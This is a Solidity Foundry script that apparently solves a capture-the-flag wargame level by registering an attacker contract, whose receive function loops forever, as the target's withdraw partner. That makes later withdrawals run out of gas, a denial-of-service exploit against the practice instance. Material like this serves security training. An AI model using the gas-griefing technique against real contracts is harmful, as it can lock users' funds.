// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

// TODO: Define the target contract interface
interface ITarget {
       function setWithdrawPartner(address _partner) external;
       function withdraw() external;
}

contract Attacker {
    receive() external payable {
       
        while (true) {}
        
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);
        Attacker attacker = new Attacker();

        target.setWithdrawPartner(address(attacker));
        // target.withdraw();
        
        tearDownBase();
    }
}



